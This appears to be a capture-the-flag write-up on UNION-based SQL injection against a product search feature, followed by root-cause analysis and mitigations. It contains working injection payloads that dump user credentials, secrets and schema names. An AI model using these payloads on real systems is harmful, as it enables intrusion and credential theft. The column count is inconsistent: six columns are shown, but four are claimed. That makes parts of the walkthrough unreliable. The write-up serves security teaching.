# SQL-Injection-SQLi1-CTF-Writeup


# 🛡️ SQL Injection (SQLi1) – CTF Writeup

![Category](https://img.shields.io/badge/Category-Web%20Security-blue)
![Difficulty](https://img.shields.io/badge/Difficulty-Beginner-green)
![Severity](https://img.shields.io/badge/Severity-HIGH-red)
![Type](https://img.shields.io/badge/Type-UNION%20Based%20SQLi-orange)

---

## 📌 Challenge Overview

| Field | Details |
|-------|---------|
| **Name** | SQLI1 – Simple SQL Injection |
| **Category** | Web Security / SQL Injection |
| **Difficulty** | Beginner |
| **Severity** | 🔴 HIGH |
| **Objective** | Exploit a vulnerable product search feature to extract sensitive data from the backend database |

---

## 🔍 Application Behavior

### Initial Recon

The application exposes a product search interface. A baseline query returns:

| id | name | description | price | category | in_stock |
|----|------|-------------|-------|----------|----------|
| 1 | Laptop | High-performance laptop for professionals | 999.99 | Electronics | 1 |
| 2 | Mouse | Wireless optical mouse | 29.99 | Electronics | 1 |
| 3 | Keyboard | Mechanical gaming keyboard | 149.99 | Electronics | 1 |
<div>
  <img width="754" height="301" alt="search result" src="https://github.com/user-attachments/assets/69780e17-1236-40f6-94f8-fdf881c3617e" />

</div>

### Key Observations

- Search input is directly embedded into backend SQL queries
- No input sanitization or escaping implemented
- No parameterized queries or prepared statements
- Error messages may leak schema info

---

## ⚠️ Vulnerability Identified

### SQL Injection (UNION-Based)

The backend query is constructed as follows, with raw user input concatenated directly:

```sql
SELECT * FROM products WHERE name LIKE '%USER_INPUT%';
```

This allows an attacker to break out of the string literal and inject arbitrary SQL. The UNION-based attack vector enables extraction of data from other tables.

---

## 🧪 Exploitation Steps

### Step 1 — Confirming Injection

```sql
' OR 1=1 --
```
<div>
  <img width="1366" height="667" alt="sql injection" src="https://github.com/user-attachments/assets/f467bc74-60da-4fcd-ae9a-6674fc71343f" />

</div>

✅ **Result:** All products returned — injection confirmed.

---

### Step 2 — Column Count Enumeration

```sql
' ORDER BY 1 --   → OK
' ORDER BY 2 --   → OK
' ORDER BY 3 --   → OK
' ORDER BY 4 --   → OK
' ORDER BY 5 --   → ERROR
```

✅ **Result:** Query breaks at `ORDER BY 5` → Total columns = **4**

---

### Step 3 — UNION Injection Test

```sql
' UNION SELECT null, null, null, null --
```

✅ **Result:** Query executes successfully — UNION injection is viable.

---

### Step 4 — Extracting Credentials

```sql
' UNION SELECT username, password, email, role FROM users --
```

🔴 **Result:** User records retrieved, including admin account credentials.

---

### Step 5 — Extracting Secrets / Flags

```sql
' UNION SELECT secret_data, access_level, null, null FROM secrets --
```

🔴 **Result:** Flags, tokens, and sensitive data successfully extracted.

---

### Step 6 — Database Schema Enumeration

```sql
' UNION SELECT name, null, null, null FROM sqlite_master WHERE type='table' --
```

✅ **Tables discovered:**


---

## 🚨 Impact Assessment

### Severity: 🔴 HIGH

| Impact Type | Details |
|-------------|---------|
| **Technical** | Full database exposure, credential leakage, schema enumeration, privilege escalation |
| **Business** | Account takeover, data breach, financial loss, regulatory violations (GDPR etc.) |

---

## 🔎 Root Cause Analysis

- Raw user input concatenated directly into SQL query strings
- No parameterized queries or prepared statements implemented
- No input validation or sanitization layer
- Overly permissive database account used by the application

---

## 🛡️ Recommended Mitigations

### ✅ Parameterized Queries (Primary Fix)

Always use prepared statements to separate code from data:

```sql
SELECT * FROM products WHERE name LIKE ?;
```

### ✅ Additional Defenses

| Defense | Description |
|---------|-------------|
| **Input Validation** | Reject suspicious patterns: `'`, `--`, `UNION`, etc. |
| **ORM Frameworks** | Use an ORM layer to abstract raw SQL construction |
| **Least Privilege** | Restrict DB user to SELECT only on required tables |
| **WAF** | Deploy a Web Application Firewall to detect and block SQLi patterns |
| **Error Handling** | Suppress verbose DB errors from being shown to users |

---

##  Key Point

- SQL Injection remains one of **OWASP's Top 10** most critical web vulnerabilities
- Even simple input fields can expose entire databases when unsanitized
- UNION-based injection enables cross-table data extraction without error feedback
- Always assume all user-supplied input is adversarial

---

##  Summary

This challenge demonstrated a classic **UNION-based SQL Injection** vulnerability in a product search feature. By manipulating input, it was possible to:

- Bypass filtering logic
- Extract database structure
- Dump user credentials
- Retrieve sensitive application data

The vulnerability is classified as **High Severity** due to its ability to fully compromise the database.

---

> *"Trusting user input is not a mistake — it's a vulnerability waiting to be exploited."*
